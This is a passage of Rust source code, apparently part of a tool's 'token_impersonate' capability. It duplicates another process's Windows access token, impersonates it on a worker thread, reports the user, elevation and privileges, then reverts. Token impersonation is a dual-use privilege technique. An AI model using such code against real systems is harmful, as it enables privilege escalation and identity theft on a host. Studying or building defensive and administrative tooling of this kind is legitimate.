                DuplicateTokenEx(src, 0x0004 | 0x0008, std::ptr::null(), 2, 2, &mut dup)
            } == 0
            {
                return Err(format!(
                    "token_impersonate: DuplicateTokenEx: {}",
                    last_os_err_msg()
                ));
            }
            let _dg = HandleGuard(dup);
            if unsafe { SetThreadToken(std::ptr::null_mut(), dup) } == 0 {
                return Err(format!(
                    "token_impersonate: SetThreadToken: {}",
                    last_os_err_msg()
                ));
            }
            let result = (|| -> Result<Value, String> {
                let mut thread_tok: Handle = 0;
                if unsafe { OpenThreadToken(GetCurrentThread(), 0x0008, 1, &mut thread_tok) } == 0 {
                    return Err(format!(
                        "token_impersonate: OpenThreadToken: {}",
                        last_os_err_msg()
                    ));
                }
                let _tg = HandleGuard(thread_tok);
                let (user_sid, account) = unsafe { token_user(thread_tok) };
                let elevated = unsafe { token_bool(thread_tok, 20) };
                let (privs, enabled) = unsafe { token_privileges(thread_tok) };
                let (acc, dom) = account.unwrap_or((String::new(), String::new()));
                Ok(json!({
                    "supported": true,
                    "os": "windows",
                    "action": "impersonate",
                    "pid": pid_u32,
                    "user_sid": user_sid,
                    "account": acc,
                    "domain": dom,
                    "elevated": elevated,
                    "privilege_count": privs.len(),
                    "privileges": privs,
                    "enabled_privileges": enabled,
                    "reverted": true,
                    "auto_reverted": true,
                    "note": "one-shot thread impersonation reverted before return; persistent impersonation requires a dedicated worker thread",
                }))
            })();
            let revert_rc = unsafe { SetThreadToken(std::ptr::null_mut(), 0) };
            let out = result?;
            if revert_rc == 0 {
                return Err(format!(
                    "token_impersonate: revert SetThreadToken: {}",
                    last_os_err_msg()
                ));
            }
            Ok(out)
        });
        match joined.join() {
            Ok(Ok(v)) => Ok(struct_result(v)),
            Ok(Err(e)) => Err(CapError::internal(e)),
            Err(_) => Err(CapError::internal("token_impersonate: worker thread panicked")),
        }
    }
}
